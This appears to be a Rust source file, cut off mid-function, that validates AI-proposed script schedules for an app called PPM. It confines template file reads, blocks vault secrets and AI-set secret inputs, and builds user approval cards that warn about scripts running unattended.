//! Script schedule proposals and project-schedule toggle cards (`src/services/schedule-proposals/`
//! at TS pin `b22b8718`):
//! - `script-proposal-file.ts`: read and SHA-256 hash `.ppm-schedule.json` files inside allowed roots
//! - `script-proposal.ts`: strict validation, `values` splitting, vault leak check, dry-run via
//!   `schedules::edit::new_schedule`, route body building, and stored-row mismatch check
//! - `script-proposal-card.ts`: approval card summaries (`scriptProposalSummary`, `withStoredScript`)
//!   always carrying `reviewInPpm` so a script schedule is allowed only in PPM
//! - `script-proposal-create.ts`: live card deps, 6-field clock formatting, stale re-checks, and
//!   insert + stored-row verification
//! - `schedule-toggle.ts`: toggle card summaries and direct DB enable/disable writes
use super::{cron, definition, edit, session, store, view};
use crate::assistant::{
    card_summary::{exact_fact, fact, mode_label},
    private_paths::{real_or_self, resolve},
};
use crate::vault::scrubber::TurnSecretScrubber;
use crate::{api, Server};
use regex::Regex;
use rusqlite::{Connection, OptionalExtension};
use serde_json::{json, Map, Value};
use sha2::{Digest, Sha256};
use std::{
    io::Read,
    path::{Path, PathBuf},
    sync::LazyLock,
};

/// Larger than any valid template (a script is at most 1 MB), small enough to read at once.
pub const MAX_PROPOSAL_FILE_BYTES: usize = 2 * 1024 * 1024;
/// What a new schedule's AI turns run in when the proposal names no mode: the Settings form's default.
pub const DEFAULT_PROPOSAL_MODE: &str = "bypassPermissions";

pub const SCRIPT_UNATTENDED_WARNING: &str = "Nobody watches this: the script runs on this machine as you — your files, your network, your accounts — every time it fires, and no one checks a run before it happens. Allow it only if you have read all of it.";
pub const SCRIPT_REVIEW_IN_PPM: &str = "A script schedule runs code unattended, so it can only be allowed in PPM, where the whole script is shown. It can be denied from here.";
/// A script schedule's mode is for the chats its `ctx.ai.chat` opens; one it sends to keeps its own (`SCRIPT_MODE_NOTE`).
pub const SCRIPT_MODE_NOTE: &str = " — a chat that already exists keeps its own mode";
const BYPASS_WARNING: &str = "Every run executes every tool without asking, with nobody watching.";

/// The most chats a card lists by name; more are counted.
const MAX_CHATS_LISTED: usize = 10;
static CHAT_ID_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)\b[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\b").unwrap());

const FIELD_ARGS: [&str; 8] = [
    "name",
    "description",
    "mode",
    "cron",
    "script",
    "inputs",
    "timeoutMinutes",
    "permissionMode",
];

#[derive(Clone, Debug, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProposalProject {
    pub name: String,
    pub path: String,
}

#[derive(Clone, Debug, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ProposalFileRef {
    /// The path as the card shows it: absolute, resolved.
    pub path: String,
    pub sha256: String,
    /// Allowed project roots this file must still reside inside when re-read after approval.
    pub roots: Vec<String>,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ProposalFile {
    pub path: String,
    pub text: String,
    pub sha256: String,
}

/// Serializable so a deferred card (`collab/deferred.rs`) keeps the very proposal it showed.
#[derive(Clone, Debug, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ScriptScheduleProposal {
    pub name: String,
    pub description: String,
    pub mode: String,
    /// `None` for an always-on script.
    pub cron: Option<String>,
    /// Canonical IANA zone the cron is read in; `None` is the machine's own.
    pub timezone: Option<String>,
    pub script: String,
    pub inputs: Vec<Value>,
    /// The values set for non-secret inputs; an input left out runs on its default.
    pub input_values: Map<String, Value>,
    /// `None` for an always-on script.
    pub timeout_ms: Option<i64>,
    pub permission_mode: String,
    pub mode_chosen: bool,
    pub project: ProposalProject,
    /// Set when the proposal came from a file: the card names it, and a changed file creates nothing.
    pub file: Option<ProposalFileRef>,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct KnownChat {
    pub title: Option<String>,
    pub project_name: Option<String>,
}

pub struct ProposalCardDeps<'a> {
    pub next_runs: Box<dyn Fn(&str, Option<&str>, usize) -> Vec<String> + Send + Sync + 'a>,
    pub machine_zone: String,
    pub chat: Box<dyn Fn(&str) -> Option<KnownChat> + Send + Sync + 'a>,
}

// ---- file reading & hashing (script-proposal-file.ts) ----

pub fn sha256_of(bytes: &[u8]) -> String {
    let digest = Sha256::digest(bytes);
    digest.iter().map(|b| format!("{b:02x}")).collect()
}

fn canonical_roots(roots: &[String]) -> Vec<PathBuf> {
    roots
        .iter()
        .filter_map(|r| {
            std::fs::canonicalize(resolve(Path::new(r)))
                .ok()
                .map(|p| crate::platform::strip_windows_verbatim_path(&p))
        })
        .collect()
}

fn is_within_roots(path: &Path, canon_roots: &[PathBuf]) -> bool {
    let clean = crate::platform::strip_windows_verbatim_path(path);
    canon_roots
        .iter()
        .any(|root| crate::platform::path_starts_with_root(&clean, root))
}

/// Opens `resolved` once and verifies root confinement and regular-file type on that exact held
/// handle before reading any bytes, then re-checks the still-open handle after reading so a
/// symlink swap, rename-out-of-root, unlink, or non-regular file cannot bypass confinement.
fn read_confined_file(
    resolved: &Path,
    roots: &[String],
    also_within: Option<&[String]>,
    where_label: &str,
) -> Result<Vec<u8>, String> {
    let canon_roots = canonical_roots(roots);
    let canon_also = also_within.map(canonical_roots);
    let allowed = |p: &Path| {
        !canon_roots.is_empty()
            && is_within_roots(p, &canon_roots)
            && canon_also
                .as_ref()
                .is_none_or(|extra| !extra.is_empty() && is_within_roots(p, extra))
    };
    // Fast pre-check before touching the filesystem: reject clearly out-of-root paths without opening.
    if !allowed(&real_or_self(resolved)) {
        return Err(format!("`file` must be inside {where_label}."));
    }
    // Single open (non-blocking on Unix so a FIFO cannot hang); every subsequent check runs on this held handle.
    let file = match crate::platform::open_nonblock(resolved, true, false) {
        Ok(f) => f,
        Err(e) => {
            #[cfg(windows)]
            if e.kind() == std::io::ErrorKind::PermissionDenied {
                if let Ok(dir) = crate::platform::open_dir_readonly(resolved) {
                    if crate::platform::fd_real_path(&dir).is_ok_and(|real| allowed(&real)) {
                        return Err("`file` is not a file.".into());
                    }
                    return Err(format!("`file` must be inside {where_label}."));
                }
            }
            let _ = e;
            return Err("`file` does not exist or cannot be read.".into());
        }
    };
    // Verify confinement on the exact open handle BEFORE inspecting or reading a single byte.
    let handle_real = crate::platform::fd_real_path(&file)
        .map_err(|_| "`file` does not exist or cannot be read.".to_owned())?;
    if !allowed(&handle_real) {
        return Err(format!("`file` must be inside {where_label}."));
    }
    let meta = file
        .metadata()
        .map_err(|_| "`file` does not exist or cannot be read.".to_owned())?;
    if !meta.is_file() {
        return Err("`file` is not a file.".into());
    }
    if meta.len() > MAX_PROPOSAL_FILE_BYTES as u64 {
        return Err("`file` is larger than 2 MB, too large to be a schedule template.".into());
    }
    let mut bytes = Vec::with_capacity((meta.len() as usize).min(MAX_PROPOSAL_FILE_BYTES));
    (&file)
        .take((MAX_PROPOSAL_FILE_BYTES + 1) as u64)
        .read_to_end(&mut bytes)
        .map_err(|_| "`file` does not exist or cannot be read.".to_owned())?;
    if bytes.len() > MAX_PROPOSAL_FILE_BYTES {
        return Err("`file` is larger than 2 MB, too large to be a schedule template.".into());
    }
    // Re-check the still-open handle after reading so a concurrent rename out of root or unlink fails closed.
    let after_real = crate::platform::fd_real_path(&file)
        .map_err(|_| "`file` does not exist or cannot be read.".to_owned())?;
    if !allowed(&after_real) {
        return Err(format!("`file` must be inside {where_label}."));
    }
    Ok(bytes)
}

/// `raw` read as a proposal file, if it is one inside `roots`.
pub fn read_proposal_file(raw: &Value, roots: &[String], where_label: &str) -> Result<ProposalFile, String> {
    let Some(raw_str) = raw.as_str().filter(|s| !s.trim().is_empty()) else {
        return Err("`file` must be the path of a .ppm-schedule.json file.".into());
    };
    if !Path::new(raw_str).is_absolute() {
        return Err("`file` must be an absolute path.".into());
    }
    let resolved = resolve(Path::new(raw_str));
    let path_str = resolved.to_string_lossy().into_owned();
    if !path_str.to_ascii_lowercase().ends_with(definition::TEMPLATE_SUFFIX) {
        return Err(format!(
            "`file` must name a schedule template, a file ending in {}.",
            definition::TEMPLATE_SUFFIX
        ));
    }
    let bytes = read_confined_file(&resolved, roots, None, where_label)?;
    let sha256 = sha256_of(&bytes);
    let text = String::from_utf8_lossy(&bytes).into_owned();
    Ok(ProposalFile { path: path_str, text, sha256 })
}

/// Whether the file still exists inside its allowed roots as a regular file holding exactly
/// the bytes the card was built from.
#[cfg(test)]
pub fn proposal_file_unchanged(file: &ProposalFileRef) -> bool {
    proposal_file_unchanged_in(file, &file.roots)
}

/// Verifies confinement against `roots` on the held open handle and checks whether the file
/// still holds the exact bytes the card was built from.
pub fn proposal_file_unchanged_in(file: &ProposalFileRef, roots: &[String]) -> bool {
    if roots.is_empty() || file.roots.is_empty() {
        return false;
    }
    read_confined_file(Path::new(&file.path), roots, Some(&file.roots), "allowed roots")
        .is_ok_and(|bytes| sha256_of(&bytes) == file.sha256)
}

// ---- proposal parsing, route body & mismatch check (script-proposal.ts) ----

fn refused(problems: &[String]) -> String {
    format!("Not proposed: {}.", problems.join("; "))
}

fn split_file_values(text: &str) -> Result<(Value, Map<String, Value>), String> {
    let Ok(data) = serde_json::from_str::<Value>(text) else {
        // Pass through whole so the template parser returns "This file is not JSON" without echoing text.
        return Ok((Value::String(text.to_owned()), Map::new()));
    };
    let Value::Object(mut map) = data else {
        return Ok((data, Map::new()));
    };
    if !map.contains_key("values") {
        return Ok((Value::Object(map), Map::new()));
    }
    let values = map.remove("values").unwrap();
    let Value::Object(values_map) = values else {
        return Err("the file's values must be an object of input key to value".into());
    };
    Ok((Value::Object(map), values_map))
}

fn js_round(x: f64) -> f64 {
    (x + 0.5).floor()
}

/// `parseScriptProposal`: validates `args` for `project`, runs vault leak check and dry-runs
/// `schedules::edit::new_schedule`.
pub fn parse_script_proposal(
    args: &Map<String, Value>,
    project: ProposalProject,
    file_roots: &[String],
    where_label: Option<&str>,
    home: &Path,
    scrubber: &TurnSecretScrubber,
) -> Result<ScriptScheduleProposal, String> {
    let where_label = where_label.unwrap_or("this chat's project folder");
    let def: Map<String, Value>;
    let mut file: Option<ProposalFileRef> = None;
    let mut file_values: Map<String, Value> = Map::new();

    if let Some(raw_file) = args.get("file") {
        let given: Vec<&str> = FIELD_ARGS
            .iter()
            .copied()
            .filter(|k| args.contains_key(*k))
            .collect();
        if !given.is_empty() {
            return Err(refused(&[format!(
                "give either `file` or the fields, not both ({} given with file)",
                given.join(", ")
            )]));
        }
        let read = read_proposal_file(raw_file, file_roots, where_label)
            .map_err(|e| format!("Not proposed: {e}"))?;
        let (template_val, vals) = split_file_values(&read.text).map_err(|e| refused(&[e]))?;
        let parsed = definition::parse_template(&template_val).map_err(|errs| {
            format!(
                "Not proposed: the file is not a valid schedule template: {}.",
                errs.join("; ")
            )
        })?;
        def = parsed.as_object().cloned().unwrap_or_default();
        file_values = vals;
        file = Some(ProposalFileRef {
            path: read.path,
            sha256: read.sha256,
            roots: file_roots.to_vec(),
        });
    } else {
        let mut built = Map::new();
        if let Some(v) = args.get("name") {
            built.insert("name".into(), v.clone());
        }
        if let Some(v) = args.get("description") {
            built.insert("description".into(), v.clone());
        }
        built.insert("kind".into(), json!("script"));
        built.insert(
            "mode".into(),
            args.get("mode")
                .filter(|v| !v.is_null())
                .cloned()
                .unwrap_or_else(|| json!("tick")),
        );
        if let Some(v) = args.get("cron") {
            built.insert("cron".into(), v.clone());
        }
        if let Some(v) = args.get("script") {
            built.insert("script".into(), v.clone());
        }
        built.insert(
            "inputs".into(),
            args.get("inputs")
                .filter(|v| !v.is_null())
                .cloned()
                .unwrap_or_else(|| json!([])),
        );
        if let Some(v) = args.get("permissionMode") {
            built.insert("permissionMode".into(), v.clone());
        }
        if let Some(minutes) = args.get("timeoutMinutes") {
            let timeout_val = match minutes.as_f64().filter(|f| f.is_finite()) {
                Some(m) => {
                    let ms = js_round(m * 60_000.0);
                    if ms.fract() == 0.0 && ms.abs() <= 9_007_199_254_740_991.0 {
                        json!(ms as i64)
                    } else {
                        json!(ms)
                    }
                }
                None => minutes.clone(),
            };
            built.insert("timeoutMs".into(), timeout_val);
        }
        if !built
            .get("name")
            .and_then(Value::as_str)
            .is_some_and(|n| !n.trim().is_empty() && definition::len16(n) <= definition::NAME_MAX)
        {
            return Err(refused(&[format!(
                "name must be 1-{} characters",
                definition::NAME_MAX
            )]));
        }
        if let Some(d) = built.get("description") {
            if !d
                .as_str()
                .is_some_and(|s| definition::len16(s) <= definition::DESCRIPTION_MAX)
            {
                return Err(refused(&[format!(
                    "description must be text of at most {} characters",
                    definition::DESCRIPTION_MAX
                )]));
            }
        }
        let problems = definition::definition_problems(&definition::Definition {
            kind: built.get("kind").cloned(),
            mode: built.get("mode").cloned(),
            cron: built.get("cron").cloned(),
            prompt: built.get("prompt").cloned(),
            script: built.get("script").cloned(),
            inputs: built.get("inputs").cloned(),
            timeout_ms: built.get("timeoutMs").cloned(),
            max_turns: built.get("maxTurns").cloned(),
            permission_mode: built.get("permissionMode").cloned(),
        });
        if !problems.is_empty() {
            return Err(refused(&problems));
        }
        def = built;
    }

    if def.get("kind").and_then(Value::as_str) != Some("script") {
        return Err(refused(&[
            "only a script schedule can be proposed here (kind \"script\")".into(),
        ]));
    }

    let mode = def
        .get("mode")
        .and_then(Value::as_str)
        .unwrap_or("tick")
        .to_owned();
    let raw_tz = args.get("timezone");
    if let Some(problem) = edit::zone_problem(raw_tz) {
        return Err(refused(&[problem]));
    }
    if raw_tz.is_some_and(edit::truthy) && mode != "tick" {
        return Err(refused(&[
            "an always-on script has no cron, so no time zone".into(),
        ]));
    }
    let timezone = if mode == "tick" {
        edit::canonical_zone(raw_tz)
    } else {
        None
    };
    let cron_expr = if mode == "tick" {
        let raw = def.get("cron").and_then(Value::as_str).unwrap_or("");
        Some(raw.split_whitespace().collect::<Vec<_>>().join(" "))
    } else {
        None
    };
    if let (Some(ref c), Some(ref tz)) = (&cron_expr, &timezone) {
        if let Some(problem) = cron::problem(c, "script", Some(tz)) {
            return Err(refused(&[problem]));
        }
    }

    let raw_inputs = def
        .get("inputs")
        .and_then(Value::as_array)
        .cloned()
        .unwrap_or_default();
    let inputs: Vec<Value> = definition::normalize_inputs(&raw_inputs)
        .into_iter()
        .map(|pairs| {
            let mut m = Map::new();
            for (k, v) in pairs {
                m.insert(k.to_owned(), v);
            }
            Value::Object(m)
        })
        .collect();

    let given_values: Map<String, Value> = match args.get("inputValues").filter(|v| !v.is_null()) {
        None => Map::new(),
        Some(Value::Object(o)) => o.clone(),
        Some(_) => {
            return Err(refused(&[
                "inputValues must be an object of input key to value".into(),
            ]))
        }
    };

    let mut values = file_values;
    for (k, v) in &given_values {
        values.insert(k.clone(), v.clone());
    }
    for (key, val) in &values {
        let from = if given_values.contains_key(key) {
            "inputValues"
        } else {
            "the file's values"
        };
        let Some(decl) = inputs.iter().find(|d| d["key"].as_str() == Some(key.as_str())) else {
            return Err(refused(&[format!(
                "{from} names \"{key}\", which the script does not declare"
            )]));
        };
        if decl["type"] == "secret" {
            return Err(refused(&[format!(
                "\"{key}\" is a secret input: its value is set by the user in Settings → Schedules, never by an AI or a file"
            )]));
        }
        if val.is_null() {
            return Err(refused(&[format!(
                "{from} gives \"{key}\" null; leave it out to run on the input's default"
            )]));
        }
    }
    if let Some(req_secret) = inputs
        .iter()
        .find(|d| d["type"] == "secret" && d["required"] == true)
    {
        let key = req_secret["key"].as_str().unwrap_or("");
        return Err(refused(&[format!(
            "the secret input \"{key}\" is required and an AI cannot set it; the user imports this one in Settings → Schedules"
        )]));
    }

    let mode_chosen = def
        .get("permissionMode")
        .and_then(Value::as_str)
        .is_some();
    let permission_mode = def
        .get("permissionMode")
        .and_then(Value::as_str)
        .unwrap_or(DEFAULT_PROPOSAL_MODE)
        .to_owned();

    let timeout_ms = if mode == "tick" {
        Some(
            def.get("timeoutMs")
                .and_then(Value::as_f64)
                .map(|n| n as i64)
                .unwrap_or_else(|| definition::default_timeout_ms("script")),
        )
    } else {
        None
    };

    let proposal = ScriptScheduleProposal {
        name: def
            .get("name")
            .and_then(Value::as_str)
            .unwrap_or("")
            .trim()
            .to_owned(),
        description: def
            .get("description")
            .and_then(Value::as_str)
            .unwrap_or("")
            .to_owned(),
        mode,
        cron: cron_expr,
        timezone,
        script: def
            .get("script")
            .and_then(Value::as_str)
            .unwrap_or("")
            .to_owned(),
        inputs,
        input_values: values,
        timeout_ms,
        permission_mode,
        mode_chosen,
        project,
        file,
    };

    // A value of the vault's locked tiers read in any chat never goes into a schedule, whether it
    // came in the arguments or in a file (the endpoint only scans the arguments).
    let probe = json!({
        "name": proposal.name,
        "description": proposal.description,
        "script": proposal.script,
        "inputs": proposal.inputs,
        "inputValues": proposal.input_values,
    });
    if let Some(leaked) = scrubber.find_in(&probe, None) {
        return Err(refused(&[format!(
            "it contains the value of the vault item \"{leaked}\"; vault values never go into a schedule, so refer to the item by name or let the user set it in Settings → Schedules"
        )]));
    }

    // The route's own rules, run dry: value types, required inputs, the cron in its zone.
    edit::new_schedule(&proposal_route_body_map(&proposal), home).map_err(|e| refused(&e.problems))?;

    Ok(proposal)
}

/// The body `POST /api/schedules` saves `p` from: every value explicit, created on.
pub fn proposal_route_body_map(p: &ScriptScheduleProposal) -> Map<String, Value> {
    let mut m = Map::new();
    m.insert("kind".into(), json!("script"));
    m.insert("mode".into(), json!(p.mode));
    m.insert("name".into(), json!(p.name));
    m.insert("description".into(), json!(p.description));
    m.insert("cron_expr".into(), json!(p.cron.as_deref().unwrap_or("")));
    m.insert("script".into(), json!(p.script));
    m.insert("inputs".into(), Value::Array(p.inputs.clone()));
    m.insert("inputValues".into(), Value::Object(p.input_values.clone()));
    if let Some(ms) = p.timeout_ms {
        m.insert("timeout_ms".into(), json!(ms));
    }
    m.insert("permission_mode".into(), json!(p.permission_mode));
    m.insert("project_path".into(), json!(p.project.path));
    if let Some(ref tz) = p.timezone {
        m.insert("timezone".into(), json!(tz));
    }
    m.insert("enabled".into(), json!(true));
    m
}

fn same_record(a: &Map<String, Value>, b: &Map<String, Value>) -> bool {
    a.len() == b.len()
        && a.iter()
            .all(|(k, v)| b.get(k).is_some_and(|w| definition::js_json(v) == definition::js_json(w)))
}

/// The first field where the stored `row` is not what the card showed, or `None` when it matches.
pub fn proposal_mismatch(row: &Value, p: &ScriptScheduleProposal, provider_id: &str) -> Option<&'static str> {
    let stored_inputs: Value = row["inputs_json"]
        .as_str()
        .and_then(|t| serde_json::from_str(t).ok())
        .unwrap_or(Value::Null);
    let stored_values: Map<String, Value> = row["input_values_json"]
        .as_str()
        .and_then(|t| serde_json::from_str::<Value>(t).ok())
        .and_then(|v| v.as_object().cloned())
        .unwrap_or_default();
    let checks: [(&'static str, bool); 14] = [
        ("kind", row["kind"].as_str() == Some("script")),
        ("mode", row["mode"].as_str() == Some(p.mode.as_str())),
        ("name", row["name"].as_str() == Some(p.name.as_str())),
        ("description", row["description"].as_str() == Some(p.description.as_str())),
        ("cron", row["cron_expr"].as_str() == Some(p.cron.as_deref().unwrap_or(""))),
        ("time zone", row["timezone"].as_str() == p.timezone.as_deref()),
        ("script", row["script"].as_str() == Some(p.script.as_str())),
        (
            "inputs",
            definition::js_json(&stored_inputs) == definition::js_json(&Value::Array(p.inputs.clone())),
        ),
        ("input values", same_record(&stored_values, &p.input_values)),
        ("folder", row["project_path"].as_str() == Some(p.project.path.as_str())),
        (
            "mode of its AI turns",
            row["permission_mode"].as_str() == Some(p.permission_mode.as_str()),
        ),
        (
            "timeout",
            p.timeout_ms.is_none_or(|ms| row["timeout_ms"].as_i64() == Some(ms)),
        ),
        ("provider", row["provider_id"].as_str() == Some(provider_id)),
        ("enabled", row["enabled"].as_i64() == Some(1)),
    ];
    checks.into_iter().find(|(_, same)| !*same).map(|(name, _)| name)
}

// ---- card summaries (script-proposal-card.ts & schedule-toggle.ts) ----

fn provider_name(id: &str) -> String {
    match id {
        "codex" => "Codex".into(),
        "claude" => "Claude".into(),
        other => other.to_owned(),
    }
}

pub fn timeout_label(ms: i64) -> String {
    if ms % 60_000 == 0 {
        let m = ms / 60_000;
        return format!("{m} minute{}", if m == 1 { "" } else { "s" });
    }
    format!("{} seconds", (ms as f64 / 1000.0 + 0.5).floor() as i64)
}

/// A value as the script receives it: text verbatim between quotes (JSON would double every
/// backslash of a Windows path, which is not the value that runs), a number or a boolean bare.
pub fn input_value_shown(v: &Value) -> String {
    match v {
        Value::String(s) => format!("\"{s}\""),
        Value::Bool(b) => b.to_string(),
        Value::Number(n) => match n.as_f64() {
            Some(f) => definition::js_number_text(f),
            None => n.to_string(),
        },
        other => other.to_string(),
    }
}

fn input_value_text(decl: &Value, values: &Map<String, Value>) -> String {
    if decl["type"] == "secret" {
        return "(secret — set by you in Settings → Schedules; none now)".into();
    }
    let key = decl["key"].as_str().unwrap_or("");
    if let Some(v) = values.get(key) {
        return input_value_shown(v);
    }
    if let Some(def) = decl.get("default").filter(|v| !v.is_null()) {
        return format!("{} (its default)", input_value_shown(def));
    }
    "(empty)".into()
}

fn js_str_of(v: &Value) -> String {
    match v {
        Value::String(s) => s.clone(),
        Value::Null => String::new(),
        Value::Bool(b) => b.to_string(),
        Value::Number(n) => n
            .as_f64()
            .map(definition::js_number_text)
            .unwrap_or_else(|| n.to_string()),
        other => other.to_string(),
    }
}

/// Every chat id the script and the input values name, each once, in the order they appear.
pub fn named_chat_ids(script: &str, inputs: &[Value], input_values: &Map<String, Value>) -> Vec<String> {
    let mut texts: Vec<String> = inputs
        .iter()
        .map(|d| {
            let key = d["key"].as_str().unwrap_or("");
            input_values
                .get(key)
                .filter(|v| !v.is_null())
                .or_else(|| d.get("default").filter(|v| !v.is_null()))
                .map(js_str_of)
                .unwrap_or_default()
        })
        .collect();
    texts.push(script.to_owned());
    let mut ids = Vec::new();
    for text in &texts {
        for m in CHAT_ID_RE.find_iter(text) {
            let id = m.as_str().to_ascii_lowercase();
            if !ids.contains(&id) {
                ids.push(id);
            }
        }
    }
    ids
}

fn chat_facts(p: &ScriptScheduleProposal, deps: &ProposalCardDeps<'_>) -> Vec<Value> {
    let ids = named_chat_ids(&p.script, &p.inputs, &p.input_values);
    let mut facts = Vec::new();
    for id in ids.iter().take(MAX_CHATS_LISTED) {
        match (deps.chat)(id) {
            None => {
                facts.push(exact_fact(
                    "Names a chat id",
                    &format!("{id} — no chat PPM knows"),
                    None,
                ));
            }
            Some(chat) => {
                let where_note = match chat.project_name.as_deref() {
                    Some(pn) if pn != p.project.name => format!(" — in another project, \"{pn}\""),
                    _ => String::new(),
                };
                let title = chat.title.as_deref().unwrap_or("Untitled chat");
                facts.push(exact_fact(
                    "Sends to chat",
                    &format!("{title} ({id}){where_note}"),
                    (!where_note.is_empty()).then_some("warning"),
                ));
            }
        }
    }
    if ids.len() > MAX_CHATS_LISTED {
        facts.push(fact(
            "More chat ids",
            &format!("{} more in the script and inputs", ids.len() - MAX_CHATS_LISTED),
            None,
        ));
    }
    if ids.is_empty() {
        facts.push(fact(
            "Sends to chat",
            "No chat id is written in the script or its inputs",
            None,
        ));
    }
    facts.push(fact(
        "It can also reach",
        "Any chat, by id, or a new one it opens (ctx.ai.chat); your notifications (ctx.notify); and whatever you can reach on this machine. Only the script below says which it does.",
        None,
    ));
    facts
}

fn when_facts_proposal(p: &ScriptScheduleProposal, deps: &ProposalCardDeps<'_>) -> Vec<Value> {
    if p.mode == "always-on" {
        return vec![fact(
            "Runs",
            "Always on: PPM keeps it running and starts it again after a crash, until it is paused",
            Some("warning"),
        )];
    }
    let zone = p.timezone.as_deref().unwrap_or(&deps.machine_zone);
    let expr = p.cron.as_deref().unwrap_or("");
    let runs = (deps.next_runs)(expr, p.timezone.as_deref(), 3);
    vec![
        exact_fact("Cron", expr, None),
        exact_fact(
            "Time zone",
            &if p.timezone.is_some() {
                zone.to_owned()
            } else {
                format!("{zone} (this machine's)")
            },
            None,
        ),
        fact(
            "Next 3 runs",
            &if runs.is_empty() {
                "Never: this expression does not fire again".into()
            } else {
                format!("{} ({zone})", runs.join(", "))
            },
            None,
        ),
        fact(
            "Timeout",
            &format!(
                "{} per run, then it is stopped",
                timeout_label(p.timeout_ms.unwrap_or_else(|| definition::default_timeout_ms("script")))
            ),
            None,
        ),
    ]
}

fn stored_inputs(s: &Value) -> (Vec<Value>, Map<String, Value>) {
    let inputs = s
        .get("inputs")
        .and_then(Value::as_array)
        .cloned()
        .or_else(|| {
            s.get("inputs_json")
                .and_then(Value::as_str)
                .and_then(|t| serde_json::from_str::<Value>(t).ok())
                .and_then(|v| v.as_array().cloned())
        })
        .unwrap_or_default();
    let values = s
        .get("inputValues")
        .and_then(Value::as_object)
        .cloned()
        .or_else(|| {
            s.get("input_values_json")
                .and_then(Value::as_str)
                .and_then(|t| serde_json::from_str::<Value>(t).ok())
                .and_then(|v| v.as_object().cloned())
        })
        .unwrap_or_default();
    (inputs, values)
}

/// `withStoredScript`: adds the stored script's inputs as facts, sets `body` to the stored script
/// (`format: "code"`), sets `warning` to [`SCRIPT_UNATTENDED_WARNING`], and sets `reviewInPpm` to
/// [`SCRIPT_REVIEW_IN_PPM`].
pub fn with_stored_script(mut summary: Value, stored: &Value) -> Value {
    let (inputs, values) = stored_inputs(stored);
    if let Some(facts) = summary.get_mut("facts").and_then(Value::as_array_mut) {
        for d in &inputs {
            let key = d["key"].as_str().unwrap_or("");
            facts.push(exact_fact(&format!("Input {key}"), &input_value_text(d, &values), None));
        }
    }
    summary["body"] = json!({
        "label": "Script (runs exactly as shown)",
        "text": stored["script"].as_str().unwrap_or(""),
        "format": "code",
    });
    summary["warning"] = json!(SCRIPT_UNATTENDED_WARNING);
    summary["reviewInPpm"] = json!(SCRIPT_REVIEW_IN_PPM);
    summary
}

/// `scriptProposalSummary`: the card for creating a proposed script schedule.
pub fn script_proposal_summary(
    p: &ScriptScheduleProposal,
    provider_id: &str,
    deps: &ProposalCardDeps<'_>,
) -> Value {
    let bypass = p.permission_mode == "bypassPermissions";
    let mut facts = vec![
        exact_fact("Name", &p.name, None),
        exact_fact("Project", &p.project.name, None),
        exact_fact("Runs in folder", &p.project.path, None),
    ];
    facts.extend(when_facts_proposal(p, deps));
    facts.extend(chat_facts(p, deps));
    for d in &p.inputs {
        let key = d["key"].as_str().unwrap_or("");
        facts.push(exact_fact(
            &format!("Input {key}"),
            &input_value_text(d, &p.input_values),
            None,
        ));
    }
    facts.push(fact(
        "Chats it opens run in",
        &format!(
            "{}{}{SCRIPT_MODE_NOTE}",
            mode_label(&p.permission_mode),
            if p.mode_chosen { "" } else { " (the default, as in the Settings form)" }
        ),
        bypass.then_some("warning"),
    ));
    facts.push(fact(
        "New chats on",
        &format!("{} (the default provider; the schedule keeps it)", provider_name(provider_id)),
        None,
    ));
    if let Some(ref f) = p.file {
        facts.push(exact_fact("From file", &f.path, None));
        facts.push(fact(
            "File SHA-256",
            &format!("{} — if the file changes before you answer, nothing is created", f.sha256),
            None,
        ));
    }
    if !p.description.is_empty() {
        facts.push(exact_fact("Description (the AI's words, not checked)", &p.description, None));
    }
    facts.push(fact(
        "After you allow",
        "It is created on and runs at its next fire; pause or delete it in Settings → Schedules",
        None,
    ));
    json!({
        "headline": format!("Create the script schedule \"{}\" in \"{}\": it runs code on this machine with nobody watching", p.name, p.project.name),
        "facts": facts,
        "body": {
            "label": "Script (runs exactly as shown)",
            "text": p.script,
            "format": "code",
        },
        "warning": SCRIPT_UNATTENDED_WARNING,
        "reviewInPpm": SCRIPT_REVIEW_IN_PPM,
    })
}

fn kind_word(kind: &str) -> &'static str {
    match kind {
        "script" => "script",
        "prompt" => "prompt",
        _ => "chat reminder",
    }
}

fn when_facts_toggle(s: &Value, deps: &ProposalCardDeps<'_>) -> Vec<Value> {
    if s["mode"] == "always-on" {
        return vec![fact(
            "Runs",
            "Always on: PPM keeps it running and starts it again after a crash",
            None,
        )];
    }
    let raw_tz = s["timezone"].as_str().filter(|z| !z.is_empty());
    let zone = raw_tz.unwrap_or(&deps.machine_zone);
    let expr = s["cron_expr"].as_str().unwrap_or("");
    let runs = (deps.next_runs)(expr, raw_tz, 3);
    vec![
        exact_fact("Cron", expr, None),
        exact_fact(
            "Time zone",
            &if raw_tz.is_some() {
                zone.to_owned()
            } else {
                format!("{zone} (this machine's)")
            },
            None,
        ),
        fact(
            "Next 3 runs",
            &if runs.is_empty() {
                "Never: this expression does not fire again".into()
            } else {
                format!("{} ({zone})", runs.join(", "))
            },
            None,
        ),
    ]
}

/// `scheduleToggleSummary`: the card for turning `s` on or pausing it from a chat's tool.
pub fn schedule_toggle_summary(
    s: &Value,
    enabled: bool,
    project: &str,
    deps: &ProposalCardDeps<'_>,
) -> Value {
    let kind_raw = s["kind"].as_str().unwrap_or("prompt");
    let kind = kind_word(kind_raw);
    let starts_script = enabled && kind_raw == "script";
    let mode = s["permission_mode"].as_str().unwrap_or("");
    let bypass = mode == "bypassPermissions";
    let name = s["name"].as_str().unwrap_or("");
    let id = s["id"].as_i64().unwrap_or(0);
    let folder = s["project_path"].as_str().unwrap_or("");

    let mut facts = vec![
        exact_fact("Schedule", &format!("{name} (#{id})"), None),
        fact(
            "Kind",
            &if s["mode"] == "always-on" {
                format!("{kind}, always on")
            } else {
                kind.to_owned()
            },
            None,
        ),
        exact_fact("Project", project, None),
        exact_fact("Runs in folder", folder, None),
    ];
    if enabled {
        facts.extend(when_facts_toggle(s, deps));
    } else {
        facts.push(fact(
            "While paused",
            "It does not run; nothing else about it changes",
            None,
        ));
    }
    if enabled && kind_raw == "script" {
        facts.push(fact(
            "Chats it opens run in",
            &format!("{}{SCRIPT_MODE_NOTE}", mode_label(mode)),
            bypass.then_some("warning"),
        ));
    } else if enabled && kind_raw != "session" {
